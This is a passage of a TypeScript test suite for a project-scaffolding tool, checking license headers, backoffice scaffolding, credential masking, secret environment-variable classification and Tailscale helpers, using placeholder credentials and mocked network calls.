    input: 'refs/heads/feat/demo 1111111111111111111111111111111111111111 refs/heads/feat/demo 0000000000000000000000000000000000000000\n',
    encoding: 'utf8',
  })
  assert.equal(workBranchRes.status, 0)
})

test('@eggysh/core legal scaffolding fidelity: stampEggyGeneratedFileHeader & renderSpdxLicenseContent', async () => {
  const {
    renderSpdxLicenseContent,
    resolveProjectLicenseLabel,
    stampEggyGeneratedFileHeader,
  } = await import('../src/blueprints/generated-header.ts')

  // 1. Proprietary ('none') must map to UNLICENSED, never coerced to MIT
  assert.equal(resolveProjectLicenseLabel('none'), 'UNLICENSED')
  assert.equal(resolveProjectLicenseLabel('UNLICENSED'), 'UNLICENSED')
  assert.equal(resolveProjectLicenseLabel('Apache-2.0'), 'Apache-2.0')

  const propCode = stampEggyGeneratedFileHeader('src/index.ts', 'export const ok = true\n', {
    license: 'none',
    year: 2026,
  })
  assert.match(propCode, /Scaffolded with Eggy \(https:\/\/eggy\.sh\)/)
  assert.match(propCode, /Blueprint engine Copyright \(c\) 2026 Eggy \(https:\/\/eggy\.sh\) \(MIT License\)\./)
  assert.match(propCode, /Project source code belongs to the repository owner\./)
  assert.match(propCode, /@license UNLICENSED/)
  assert.equal(propCode.includes('@license MIT'), false)

  // 2. Customer LICENSE files are never mutated with Eggy copyright lines
  const rawCustomerLicense = 'Custom License Body\nCopyright (c) 2026 Acme Corp\n'
  assert.equal(
    stampEggyGeneratedFileHeader('LICENSE', rawCustomerLicense, { license: 'Apache-2.0' }),
    rawCustomerLicense
  )

  // 3. All 7 SPDX licenses render full verbatim SPDX legal texts; 'none' renders empty string
  assert.equal(renderSpdxLicenseContent({ license: 'none', copyrightHolder: 'Acme Corp' }), '')
  const expectedVerbatims: Record<string, RegExp> = {
    MIT: /Permission is hereby granted, free of charge, to any person obtaining a copy/,
    'Apache-2.0': /TERMS AND CONDITIONS FOR USE, REPRODUCTION, AND DISTRIBUTION[\s\S]*END OF TERMS AND CONDITIONS/,
    'GPL-3.0': /GNU GENERAL PUBLIC LICENSE[\s\S]*Version 3, 29 June 2007[\s\S]*17\. Interpretation of Sections 15 and 16\./,
    'MPL-2.0': /Mozilla Public License Version 2\.0[\s\S]*Exhibit A - Source Code Form License Notice/,
    'BSD-3-Clause': /Redistribution and use in source and binary forms[\s\S]*Neither the name of Acme Corp nor the names of its contributors/,
    ISC: /Permission to use, copy, modify, and\/or distribute this software for any purpose/,
    Unlicense: /This is free and unencumbered software released into the public domain\./,
  }
  for (const spdx of ['MIT', 'Apache-2.0', 'GPL-3.0', 'MPL-2.0', 'BSD-3-Clause', 'ISC', 'Unlicense']) {
    const rendered = renderSpdxLicenseContent({
      license: spdx,
      copyrightHolder: 'Acme Corp',
      year: 2026,
    })
    assert.ok(rendered.includes('SPDX-License-Identifier:'), `${spdx} must include SPDX-License-Identifier`)
    assert.ok(rendered.includes('Copyright (c) 2026 Acme Corp'), `${spdx} must attribute customer holder`)
    assert.match(rendered, expectedVerbatims[spdx]!, `${spdx} must render complete verbatim SPDX text`)
    assert.match(
      rendered,
      /(?:^|\s|\()https:\/\/spdx\.org\/licenses\/[A-Za-z0-9.-]+/m,
      `${spdx} must include canonical SPDX URI`
    )
    assert.equal(rendered.includes('Copyright (c) 2026 Eggy'), false, `${spdx} must never inject Eggy copyright`)
  }
})

test('@eggysh/core fullstack Backoffice default, preset round-trip & HTML Owner bootstrap email', async () => {
  const {
    architectureContainsFullstack,
    createDefaultEggyCreatePresetState,
    DEFAULT_EGGY_PRESET_TOKEN,
    decodeEggyCreatePresetToken,
    encodeEggyCreatePresetToken,
  } = await import('../src/presets/index.ts')
  const { buildBackofficeOwnerBootstrapScriptMjs } = await import(
    '../src/blueprints/backoffice-scaffold.ts'
  )

  assert.equal(architectureContainsFullstack('fullstack'), true)
  assert.equal(
    architectureContainsFullstack('custom', { webFrontend: true, backendApi: true }),
    true
  )
  assert.equal(architectureContainsFullstack('frontend'), false)
  assert.equal(architectureContainsFullstack('backend'), false)
  assert.equal(
    architectureContainsFullstack('custom', { webFrontend: true, backendApi: false }),
    false
  )

  const defState = createDefaultEggyCreatePresetState()
  assert.equal(defState.surfaces.backoffice, true)
  assert.equal(defState.domainConfig.enableBackoffice, true)
  assert.equal(encodeEggyCreatePresetToken(defState), DEFAULT_EGGY_PRESET_TOKEN)

  const decodedDefault = decodeEggyCreatePresetToken(DEFAULT_EGGY_PRESET_TOKEN)
  assert.equal(decodedDefault.surfaces.backoffice, true)
  assert.equal(decodedDefault.domainConfig.enableBackoffice, true)

  const disabled = createDefaultEggyCreatePresetState()
  disabled.surfaces.backoffice = false
  disabled.domainConfig.enableBackoffice = false
  const disabledToken = encodeEggyCreatePresetToken(disabled)
  assert.notEqual(disabledToken, DEFAULT_EGGY_PRESET_TOKEN)
  const decodedDisabled = decodeEggyCreatePresetToken(disabledToken)
  assert.equal(decodedDisabled.surfaces.backoffice, false)
  assert.equal(decodedDisabled.domainConfig.enableBackoffice, false)

  // Legacy V5 saved token still decodes accurately
  assert.equal(decodeEggyCreatePresetToken('e1dceIwKV').surfaces.backoffice, true)

  const scriptSrc = buildBackofficeOwnerBootstrapScriptMjs({
    brandName: 'Acme App',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(scriptSrc, /html:\s*buildOwnerEmailHtml\(\)/)
  assert.match(scriptSrc, /First-Time Owner Access/)
  assert.match(scriptSrc, /Acme App Backoffice/)
  assert.match(scriptSrc, /const saltBuf = randomBytes\(16\)/)
  assert.match(scriptSrc, /scryptSync\(password, saltBuf, 64/)

  const { getIntegrationProviderSpec } = await import('../src/integrations-catalog.ts')
  const waProvider = getIntegrationProviderSpec('whatsapp-cloud')
  assert.ok(waProvider, 'Expected whatsapp-cloud integration catalog entry')
  const tplField = waProvider.fields.find((f) => f.key === 'WHATSAPP_OTP_TEMPLATE_NAME')
  const modeField = waProvider.fields.find((f) => f.key === 'WHATSAPP_OTP_DELIVERY_MODE')
  assert.ok(tplField?.helperText && /131042/.test(tplField.helperText))
  assert.ok(modeField && modeField.placeholder === 'auto')

  const { buildFeaturesEnvLines } = await import('../src/features-preset.ts')
  const fullstackCfg = createDefaultUserConfiguration('fullstack')
  const envLines = buildFeaturesEnvLines(
    fullstackCfg.auth!,
    fullstackCfg.email!,
    'acme-app',
    fullstackCfg.monitoring,
    fullstackCfg.stack
  ).join('\n')
  assert.match(envLines, /WHATSAPP_OTP_DELIVERY_MODE=auto/)

  // Scaffolded Backoffice data tables enforce responsive min-w-[...] horizontal scroll guards
  const { buildRunnableBackofficeAppFiles } = await import('../src/blueprints/backoffice-scaffold.ts')
  const { createDefaultShadcnConfiguration } = await import('../src/shadcn-preset.ts')
  const scaffoldFiles = new Map(
    buildRunnableBackofficeAppFiles({
      repoName: 'acme-app',
      brandName: 'Acme App',
      description: 'Acme Backoffice',
      prodOrigin: 'https://acme.example',
      shadcn: createDefaultShadcnConfiguration(),
    })
  )
  assert.match(
    scaffoldFiles.get('apps/backoffice/components/views/users-tab.tsx') ?? '',
    /<Table className="min-w-\[820px\]">/
  )
  assert.match(
    scaffoldFiles.get('apps/backoffice/components/views/workspaces-tab.tsx') ?? '',
    /<Table className="min-w-\[680px\]">/
  )
  assert.match(
    scaffoldFiles.get('apps/backoffice/components/views/tickets-tab.tsx') ?? '',
    /<Table className="min-w-\[640px\]">/
  )
  assert.match(
    scaffoldFiles.get('apps/backoffice/components/views/audit-tab.tsx') ?? '',
    /<Table className="min-w-\[600px\]">/
  )
  assert.match(
    scaffoldFiles.get('apps/backoffice/components/views/cookies-tab.tsx') ?? '',
    /<Table className="min-w-\[700px\]">/
  )
  assert.match(
    scaffoldFiles.get('apps/backoffice/components/backoffice-console-shell.tsx') ?? '',
    /id: 'cookies', label: 'Cookies & Consent'/
  )
  const boTypesSrc = scaffoldFiles.get('apps/backoffice/lib/backoffice-types.ts') ?? ''
  assert.match(boTypesSrc, /users:\s*\[\]/)
  assert.match(boTypesSrc, /tickets:\s*\[\]/)
  assert.match(boTypesSrc, /incidents:\s*\[\]/)
  assert.match(boTypesSrc, /cookies:\s*\[\]/)
})

test('email notification preferences default to GDPR/CASL-compliant opt-in for broadcasts', async () => {
  const {
    DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES,
    DEFAULT_USER_NOTIFICATION_PREFERENCES,
    EMAIL_SUBSCRIPTION_TOPICS,
    OPTIONAL_EMAIL_PREFERENCE_KEYS,
  } = await import('../src/notification-types.ts')

  assert.deepEqual([...EMAIL_SUBSCRIPTION_TOPICS], ['releases', 'status'])
  assert.equal(OPTIONAL_EMAIL_PREFERENCE_KEYS.length, 5)
  assert.equal(DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES.securityAndBillingLocked, true)
  assert.equal(DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES.loginAlertsEnabled, true)
  assert.equal(DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES.workspaceActivityEnabled, true)
  assert.equal(DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES.supportUpdatesEnabled, true)
  assert.equal(DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES.releaseUpdatesEnabled, false)
  assert.equal(DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES.statusAlertsEnabled, false)
  assert.deepEqual(
    DEFAULT_USER_NOTIFICATION_PREFERENCES.emailPreferences,
    DEFAULT_USER_EMAIL_NOTIFICATION_PREFERENCES
  )
})

test('CodeQL linear sanitizers & unbiased cryptographic helpers behave deterministically', async () => {
  const { generateRecoveryCodes } = await import('../src/mfa-webauthn.ts')
  const { maskIntegrationFieldValue } = await import('../src/integrations-catalog.ts')
  const { normalizeTelegramBotUsername } = await import('../src/messaging-types.ts')
  const { buildOAuthCallbackUrl } = await import('../src/oauth-providers.ts')
  const { resolveSelfHostedInstanceOrganization } = await import('../src/org-team-types.ts')
  const { normalizeSuggestedRepoSlug } = await import('../src/presets/preset-state-and-matrix.ts')
  const {
    isPlaceholderDomainInput,
    normalizeUserRootDomainInput,
    createDefaultVercelHostingConfiguration,
  } = await import('../src/scaffolding/action-pins-and-config.ts')

  const codes = generateRecoveryCodes(10)
  assert.equal(codes.length, 10)
  for (const code of codes) {
    assert.match(code, /^[23456789ABCDEFGHJKLMNPQRSTUVWXYZ]{4}-[23456789ABCDEFGHJKLMNPQRSTUVWXYZ]{4}$/)
  }

  assert.equal(
    maskIntegrationFieldValue('postgresql://admin:s3cr3tPass@db.internal:5432/app', true),
    'postgresql://admin:••••••••@db.internal:5432/app'
  )
  assert.equal(
    maskIntegrationFieldValue('postgresql://:s3cr3tPass@db.internal:5432/app', true),
    'postgresql://:••••••••@db.internal:5432/app'
  )
  assert.equal(
    maskIntegrationFieldValue('redis://:s3cr3tPass@cache.internal:6379?tls=true&password=extra', true),
    'redis://:••••••••@cache.internal:6379?tls=true&password=••••••••'
  )
  assert.equal(
    maskIntegrationFieldValue('amqps://worker:s3cr3tPass@mq.internal:5671/vhost', true),
    'amqps://worker:••••••••@mq.internal:5671/vhost'
  )
  assert.equal(
    maskIntegrationFieldValue('https://api.example.com/v1/connect?sslmode=require&api_key=s3cr3tKey', true),
    'https://api.example.com/••••••••?sslmode=require&api_key=••••••••'
  )
  assert.equal(maskIntegrationFieldValue('https://username-token:s3cr3tPass@api.example.com/connect', true), 'https://••••••••:••••••••@api.example.com/••••••••')
  assert.equal(maskIntegrationFieldValue('https://:s3cr3tPass@api.example.com/connect', true), 'https://:••••••••@api.example.com/••••••••')
  assert.equal(maskIntegrationFieldValue('https://tokenonly@api.example.com/connect', true), 'https://••••••••@api.example.com/••••••••')
  assert.equal(maskIntegrationFieldValue('https://api.example.com/connect?api_key=hidden#access_token=frag-cred', true), 'https://api.example.com/••••••••?api_key=••••••••#••••••••')
  assert.equal(maskIntegrationFieldValue('https://api.example.com/connect#access_token=SECRET123456?flag', true), 'https://api.example.com/••••••••#••••••••')
  assert.equal(maskIntegrationFieldValue('https://api.example.com/connect?c2VjcmV0dG9rZW4=#status', true), 'https://api.example.com/••••••••?••••••••#••••••••')
  assert.equal(maskIntegrationFieldValue('https://api.example.com/connect?YWJjZA==&sslmode=require', true), 'https://api.example.com/••••••••?••••••••&sslmode=require')
  assert.equal(maskIntegrationFieldValue('https://api.example.com/connect?#frag', true), 'https://api.example.com/••••••••?#••••••••')
  assert.equal(maskIntegrationFieldValue('postgresql://admin:s3cr3tPass@db.internal:5432/app?bareflag#sect', true), 'postgresql://admin:••••••••@db.internal:5432/app?bareflag#sect')
  assert.equal(maskIntegrationFieldValue('https://api.example.com/connect?abcdef123456&sslmode=require', true), 'https://api.example.com/••••••••?••••••••&sslmode=require')
  assert.equal(
    maskIntegrationFieldValue('https://hooks.slack.com/services/T000/B000/SECRET1234', true),
    'http••••••••1234'
  )
  assert.equal(normalizeTelegramBotUsername('https://t.me/@EggySecurityBot?start=abc'), 'EggySecurityBot')
  assert.equal(buildOAuthCallbackUrl('https://eggy.sh///', 'google'), 'https://eggy.sh/auth/google/callback')
  assert.equal(
    resolveSelfHostedInstanceOrganization({ EGGY_SELF_HOSTED_ORG: '---Acme---Corp---' })?.slug,
    'acme-corp'
  )
  assert.equal(normalizeSuggestedRepoSlug('___My---App...'), 'my-app')
  assert.equal(isPlaceholderDomainInput('https://sub.example.com:8443/path'), true)
  assert.equal(normalizeUserRootDomainInput('https://www.acme.dev///'), 'acme.dev')
  assert.equal(createDefaultVercelHostingConfiguration('---My App---').projectName, 'my-app')
})

test('scaffolded deploy & release workflows guard private-repo actions/attest and emit unprotected repo warnings', async () => {
  const {
    buildBackendCoolifyDeployWorkflowYaml,
    buildBackendVercelDeployWorkflowYaml,
    buildBackendMauDeployWorkflowYaml,
    createDefaultBackendConfiguration
  } = await import('../src/backend-preset.ts')
  const { buildWorkflowFiles, createDefaultUserConfiguration } = await import('../src/scaffolding.ts')
  const { buildEggyGitflowStrictMarkdown } = await import('../src/blueprints/autopilot-and-tests.ts')

  const vercelWf = buildBackendVercelDeployWorkflowYaml('main', 'dev')
  const coolifyWf = buildBackendCoolifyDeployWorkflowYaml('main', 'dev')
  const mauWf = buildBackendMauDeployWorkflowYaml(createDefaultBackendConfiguration(), 'main')
  for (const wf of [vercelWf, coolifyWf, mauWf]) {
    assert.match(wf, /Warn When Deploying Unprotected GitHub Repository/)
    assert.match(wf, /::warning title=Unprotected GitHub Repository \(Deploy Proceeding\)::/)
    assert.match(wf, /GITHUB_STEP_SUMMARY/)
  }

  const scaffolded = buildWorkflowFiles({
    ...createDefaultUserConfiguration('npm-library'),
    owner: 'eggysh',
    repoName: 'private-pkg',
    workflowMode: 'unified-action',
    projectType: 'npm-library',
    publishGithubPackages: true
  })
  const releaseWf = scaffolded.find((f) => f.path === '.github/workflows/release.yml')?.content ?? ''
  assert.match(releaseWf, /github\.event\.repository\.private == false \|\| vars\.ENABLE_ATTESTATIONS == 'true'/)

  const strictMd = buildEggyGitflowStrictMarkdown({
    repoName: 'private-pkg',
    mainBranch: 'main',
    devBranch: 'dev'
  })
  assert.match(strictMd, /Unprotected Repository Compatibility/)
  assert.match(strictMd, /delete_branch_on_merge: false/)
  assert.match(strictMd, /Pre-Release Clean Remote Gate & 2-Stage Dependabot Pool SOP/)
  assert.match(strictMd, /eggy deps pool --all/)
  assert.match(strictMd, /eggy deps check/)
  assert.match(strictMd, /eggy deps promote --pool/)
})

test('Universal private secret policy enforces sensitive/secret mode across all 3rd parties and scaffolding', async () => {
  const {
    assertNoClientExposedSecret,
    buildCloudflareEnvVarBinding,
    buildCoolifyEnvVarPayload,
    buildDeepsecInitCommandArgs,
    buildExpoEasEnvCreateArgs,
    buildGitHubActionsEnvCommandArgs,
    buildNetlifyEnvVarPayload,
    classifyEnvVariable,
    isSecretOrSensitiveEnvKey,
    resolveVercelEnvTargetGroups,
    resolveVercelEnvType,
    upsertVercelEnvVarPrivate
  } = await import('../src/blueprints/secret-env-policy.ts')
  const { generateAllConfigurationArtifacts, createDefaultUserConfiguration } = await import('../src/scaffolding.ts')

  // Secrets & unknown server vars default to private/sensitive (fail-closed)
  assert.equal(isSecretOrSensitiveEnvKey('SLACK_BOT_TOKEN'), true)
  assert.equal(isSecretOrSensitiveEnvKey('POSTHOG_PROJECT_API_KEY'), true)
  assert.equal(resolveVercelEnvType('SLACK_BOT_TOKEN', { forcePlain: true }), 'sensitive')
  assert.equal(resolveVercelEnvType('UNKNOWN_SERVER_FLAG'), 'sensitive')
  assert.equal(resolveVercelEnvType('APP_URL'), 'plain')
  assert.equal(resolveVercelEnvType('NEXT_PUBLIC_POSTHOG_KEY'), 'plain')

  // Client-exposed secret keys & values are rejected
  assert.throws(() => assertNoClientExposedSecret('NEXT_PUBLIC_STRIPE_SECRET', 'val'), /client-exposed/)
  const fakeSlackVal = `${'xoxb'}-1234567890-abcdef123456`
  assert.throws(() => assertNoClientExposedSecret('NEXT_PUBLIC_APP_ID', fakeSlackVal), /secret-shaped/)

  // Vercel production target isolation
  assert.deepEqual(resolveVercelEnvTargetGroups('sensitive', ['production', 'preview', 'development']), [
    ['production'],
    ['preview', 'development']
  ])
  assert.deepEqual(resolveVercelEnvTargetGroups('plain', ['production', 'preview']), [['production', 'preview']])

  // Multi-provider payloads
  const ghRes = buildGitHubActionsEnvCommandArgs('GITHUB_WEBHOOK_SECRET', { repo: 'acme/app', environment: 'production' })
  assert.equal(ghRes.storage, 'secret')
  assert.equal(ghRes.secretName, 'GH_WEBHOOK_SECRET')
  assert.deepEqual(ghRes.args, ['secret', 'set', 'GH_WEBHOOK_SECRET', '--repo', 'acme/app', '--env', 'production'])

  const coolifySecret = buildCoolifyEnvVarPayload('AUTH_SECRET', 's'.repeat(32), { isPreview: true })
  assert.equal(coolifySecret.is_shown_once, true)
  assert.equal(coolifySecret.is_build_time, false)
  assert.equal(coolifySecret.is_literal, true)
  assert.equal(coolifySecret.is_preview, false)

  const cfBinding = buildCloudflareEnvVarBinding('RESEND_API_KEY', `${'re'}_test_1234567890123456`)
  assert.equal(cfBinding.type, 'secret_text')

  const easArgs = buildExpoEasEnvCreateArgs('EXPO_APPLE_PASSWORD', { environment: 'production' })
  assert.deepEqual(easArgs, ['env:create', '--name', 'EXPO_APPLE_PASSWORD', '--environment', 'production', '--visibility', 'secret', '--non-interactive'])

  const netlifyPayload = buildNetlifyEnvVarPayload('DATABASE_URL', 'postgres://u:p@db.example:5432/app')
  assert.equal(netlifyPayload.is_secret, true)
  assert.deepEqual(netlifyPayload.scopes, ['functions', 'runtime'])

  // Unified classification
  const cls = classifyEnvVariable('BETTERSTACK_WEBHOOK_SECRET')
  assert.equal(cls.vercelType, 'sensitive')
  assert.equal(cls.githubStorage, 'secret')
  assert.equal(cls.cloudflareType, 'secret_text')
  assert.equal(cls.easVisibility, 'secret')
  assert.equal(cls.netlify.is_secret, true)

  // upsertVercelEnvVarPrivate reconciles legacy HTTP 400 combined/encrypted conflict
  const calls: Array<{ url: string; method: string; body?: string }> = []
  let postCount = 0
  const mockFetch = (async (input: string | URL | Request, init?: RequestInit) => {
    const url = String(input)
    const method = init?.method || 'GET'
    calls.push({ url, method, body: typeof init?.body === 'string' ? init.body : undefined })
    if (method === 'GET') {
      return new Response(
        JSON.stringify({
          envs: [
            {
              id: 'env_old_1',
              key: 'SLACK_BOT_TOKEN',
              type: 'encrypted',
              target: ['production', 'preview', 'development']
            }
          ]
        }),
        { status: 200 }
      )
    }
    if (method === 'DELETE') {
      return new Response('{}', { status: 200 })
    }
    postCount += 1
    if (postCount === 1) {
      return new Response(JSON.stringify({ error: { message: 'Production conflict' } }), { status: 400 })
    }
    return new Response(JSON.stringify({ created: true }), { status: 200 })
  }) as typeof fetch

  const up = await upsertVercelEnvVarPrivate({
    fetchFn: mockFetch,
    token: 'vercel-test-tok',
    projectRef: 'eggy-api',
    key: 'SLACK_BOT_TOKEN',
    value: fakeSlackVal,
    targets: ['production', 'preview', 'development']
  })
  assert.equal(up.ok, true)
  assert.equal(up.envType, 'sensitive')
  assert.deepEqual(up.reconciledDeletedIds, ['env_old_1'])
  assert.ok(calls.some((c) => c.method === 'DELETE' && c.url.endsWith('/env/env_old_1')))

  // Scaffolding emits eggy/SECRET_ENV_POLICY.md & eggy/scaffolding/secret-env-policy.ts
  const cfg = createDefaultUserConfiguration('fullstack')
  const artifacts = generateAllConfigurationArtifacts(cfg)
  const policyMd = artifacts.find((a) => a.path === 'eggy/SECRET_ENV_POLICY.md')?.content ?? ''
  const policyTs = artifacts.find((a) => a.path === 'eggy/scaffolding/secret-env-policy.ts')?.content ?? ''
  const vercelMd = artifacts.find((a) => a.path === 'eggy/VERCEL_INTEGRATIONS.md')?.content ?? ''
  const featuresMd = artifacts.find((a) => a.path === 'eggy/FEATURES_SETUP.md')?.content ?? ''
  const stackMd = artifacts.find((a) => a.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? ''
  const envExample = artifacts.find((a) => a.path === '.env.example')?.content ?? ''
  const verifySec = artifacts.find((a) => a.path === 'scripts/verify-security.mjs')?.content ?? ''
  assert.match(policyMd, /type: "sensitive"/)
  assert.match(policyMd, /Coolify v4/)
  assert.match(policyMd, /Cloudflare Workers/)
  assert.match(policyTs, /export function resolveVercelEnvType/)
  assert.match(vercelMd, /eggy\/SECRET_ENV_POLICY\.md/)
  assert.match(vercelMd, /type: "sensitive"/)
  assert.match(featuresMd, /eggy\/SECRET_ENV_POLICY\.md/)
  assert.match(stackMd, /eggy\/SECRET_ENV_POLICY\.md/)
  assert.match(envExample, /eggy\/SECRET_ENV_POLICY\.md/)
  assert.match(verifySec, /CLIENT_EXPOSED_SECRET_RE/)
  assert.match(verifySec, /VERCEL_ENCRYPTED_TYPE_RE/)
  assert.match(verifySec, /GH_PLAIN_VARIABLE_SECRET_RE/)

  // Opt-in Slack Operations Hub scaffolding in .env.example & user .md guides
  const slackCfg = createDefaultUserConfiguration('fullstack')
  assert.ok(slackCfg.stack)
  slackCfg.stack = { ...slackCfg.stack, messaging: 'slack' }
  const slackArtifacts = generateAllConfigurationArtifacts(slackCfg)
  const slackEnv = slackArtifacts.find((a) => a.path === '.env.example')?.content ?? ''
  const slackFeaturesMd = slackArtifacts.find((a) => a.path === 'eggy/FEATURES_SETUP.md')?.content ?? ''
  const slackEggyReadme = slackArtifacts.find((a) => a.path === 'eggy/README.md')?.content ?? ''
  const slackStackMd = slackArtifacts.find((a) => a.path === 'eggy/THIRD_PARTY_STACK.md')?.content ?? ''
  assert.match(slackEnv, /SLACK_BOT_TOKEN=/)
  assert.match(slackEnv, /SLACK_CHANNEL_MAP_JSON=/)
  assert.match(slackEnv, /EGGY_SLACK_BRIDGE_SECRET=/)
  assert.match(slackFeaturesMd, /Slack Operations Hub \(`eggy slack`/)
  assert.match(slackFeaturesMd, /Smart Collision Guard/)
  assert.match(slackEggyReadme, /`eggy slack`/)
  assert.match(slackStackMd, /eggy\/SLACK_OPS_SETUP\.md/)

  // Deepsec (vercel-labs/deepsec) command builder & scaffolding best-practice guards
  const defaultDeepsec = buildDeepsecInitCommandArgs()
  assert.equal(defaultDeepsec.command, 'pnpm')
  assert.deepEqual(defaultDeepsec.args, [
    'dlx',
    'deepsec',
    'init',
    '--max-cost-usd',
    '10',
    '--max-duration',
    '30m'
  ])
  const scopedDeepsec = buildDeepsecInitCommandArgs({
    packageManager: 'npm',
    maxCostUsd: 25,
    maxDuration: '2h',
    agent: 'claude',
    modelAuth: 'gateway',
    diff: 'staged',
    headless: true
  })
  assert.equal(scopedDeepsec.command, 'npx')
  assert.deepEqual(scopedDeepsec.args, [
    'deepsec',
    'init',
    '--max-cost-usd',
    '25',
    '--max-duration',
    '2h',
    '--agent',
    'claude',
    '--model-auth',
    'gateway',
    '--diff-staged',
    '--headless'
  ])
  assert.throws(() => buildDeepsecInitCommandArgs({ maxCostUsd: 0 }), /max-cost-usd/)
  assert.throws(() => buildDeepsecInitCommandArgs({ maxCostUsd: 5000 }), /max-cost-usd/)
  assert.throws(() => buildDeepsecInitCommandArgs({ maxDuration: '30s' }), /max-duration/)
  assert.throws(
    () => buildDeepsecInitCommandArgs({ agent: 'unknown' as 'claude' }),
    /--agent/
  )
  assert.throws(
    () => buildDeepsecInitCommandArgs({ modelAuth: 'env' as 'gateway' }),
    /--model-auth/
  )

  const nextJsMd = artifacts.find((a) => a.path === 'eggy/NEXTJS_BEST_PRACTICES.md')?.content ?? ''
  const prodMd = artifacts.find((a) => a.path === 'eggy/PRODUCTION_READINESS.md')?.content ?? ''
  assert.match(verifySec, /FORBIDDEN_DEEPSEC_PATH_RE/)
  assert.match(verifySec, /"\.deepsec"/)
  assert.match(verifySec, /\.deepsec\/ directory exists on disk without '\.deepsec\/' in \.gitignore/)
  assert.match(nextJsMd, /Deep AI Security Auditing \(Vercel Labs Deepsec/)
  assert.match(nextJsMd, /pnpm dlx deepsec init --max-cost-usd 10 --max-duration 30m/)
  assert.match(vercelMd, /eggy vercel deepsec/)
  assert.match(prodMd, /pnpm security:deepsec/)
  assert.match(policyMd, /Vercel Labs Deepsec/)
})

test('backoffice Tailscale helpers, sensitive env classifier, 2-tier VPN module, & turnkey provisioner script', async () => {
  const { mkdtempSync, rmSync, writeFileSync } = await import('node:fs')
  const { tmpdir } = await import('node:os')
  const { join } = await import('node:path')
  const { pathToFileURL } = await import('node:url')
  const {
    BACKOFFICE_PLAIN_ENV_KEYS,
    buildBackofficeBlueprintMarkdown,
    buildBackofficeEnvLines,
    buildBackofficeProvisionScriptMjs,
    buildBackofficeVpnModuleTs,
    buildRunnableBackofficeAppFiles,
    isBackofficeSensitiveEnvKey,
    resolveTailscaleOAuthCredentialsFromEnv,
    verifyTailscaleControlPlaneAccess,
  } = await import('../src/blueprints/backoffice-scaffold.ts')
  const { createDefaultShadcnConfiguration } = await import('../src/shadcn-preset.ts')

  const fakeOAuthSecret = ['tskey', 'client', 'kAutoId123', 'mockSecretValue999'].join('-')
  const fakeApiKey = ['tskey', 'api', 'kApiId456', 'mockKeyValue888'].join('-')

  assert.equal(BACKOFFICE_PLAIN_ENV_KEYS.has('BACKOFFICE_TAILSCALE_TAILNET'), true)
  assert.equal(isBackofficeSensitiveEnvKey('BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET'), true)
  assert.equal(isBackofficeSensitiveEnvKey('BACKOFFICE_TAILSCALE_API_KEY'), true)
  assert.equal(isBackofficeSensitiveEnvKey('BACKOFFICE_VPN_HEADER_SECRET'), true)
  assert.equal(isBackofficeSensitiveEnvKey('BACKOFFICE_OWNER_PASSWORD_HASH'), true)
  assert.equal(isBackofficeSensitiveEnvKey('BACKOFFICE_TAILSCALE_TAILNET'), false)
  assert.equal(isBackofficeSensitiveEnvKey('NEXT_PUBLIC_BACKOFFICE_URL'), false)

  const resolvedAuto = resolveTailscaleOAuthCredentialsFromEnv({
    TAILSCALE_OAUTH_CLIENT_SECRET: fakeOAuthSecret,
  })
  assert.equal(resolvedAuto.authMode, 'oauth')
  assert.equal(resolvedAuto.oauthClientId, 'kAutoId123')
  assert.equal(resolvedAuto.tailnet, '-')

  assert.throws(
    () =>
      resolveTailscaleOAuthCredentialsFromEnv({
        BACKOFFICE_TAILSCALE_OAUTH_CLIENT_ID: 'kWrongId999',
        BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET: fakeOAuthSecret,
      }),
    /Mismatched Tailscale OAuth client ID/
  )

  const resolvedApi = resolveTailscaleOAuthCredentialsFromEnv({
    BACKOFFICE_TAILSCALE_API_KEY: fakeApiKey,
    BACKOFFICE_TAILSCALE_TAILNET: 'acme.ts.net',
  })
  assert.equal(resolvedApi.authMode, 'api-key')
  assert.equal(resolvedApi.tailnet, 'acme.ts.net')

  const verified = await verifyTailscaleControlPlaneAccess({
    oauthClientSecret: fakeOAuthSecret,
    tailnet: '-',
    fetchFn: async (url) => {
      const u = String(url)
      if (u.includes('/oauth/token')) {
        return new Response(JSON.stringify({ access_token: 'tok_verified', expires_in: 3600 }), {
          status: 200,
        })
      }
      return new Response(
        JSON.stringify({
          devices: [
            { authorized: true, connectedToControl: true, os: 'macOS' },
            { authorized: true, connectedToControl: true, os: 'iOS' },
            { authorized: true, connectedToControl: false, os: 'linux' },
          ],
        }),
        { status: 200 }
      )
    },
  })
  assert.equal(verified.ok, true)
  assert.equal(verified.authMode, 'oauth')
  assert.equal(verified.totalDevices, 3)
  assert.equal(verified.connectedDevices, 2)
  assert.deepEqual(verified.connectedOsFamilies, ['ios', 'macos'])

  const envLines = buildBackofficeEnvLines({ backofficeOrigin: 'https://backoffice.acme.example' })
  assert.ok(envLines.includes('BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET='))
  assert.ok(envLines.includes('BACKOFFICE_OWNER_PASSWORD_HASH='))
  assert.ok(envLines.includes('# BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1'))
  assert.ok(envLines.includes('# BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1'))

  const provisionScript = buildBackofficeProvisionScriptMjs({
    brandName: 'Acme Cloud',
    repoName: 'acme-cloud',
    backofficeOrigin: 'https://backoffice.acme.example',
  })
  assert.match(provisionScript, /api\.tailscale\.com\/api\/v2\/oauth\/token/)
  assert.match(provisionScript, /type: envType/)
  assert.match(provisionScript, /'sensitive'/)

  const files = new Map(
    buildRunnableBackofficeAppFiles({
      repoName: 'acme-cloud',
      brandName: 'Acme Cloud',
      description: 'Acme Cloud Backoffice',
      prodOrigin: 'https://acme.example',
      backofficeOrigin: 'https://backoffice.acme.example',
      shadcn: createDefaultShadcnConfiguration(),
    })
  )
  assert.ok(files.has('scripts/provision-backoffice.mjs'))
  const { execFileSync } = await import('node:child_process')
  for (const [relPath, fileContent] of files.entries()) {
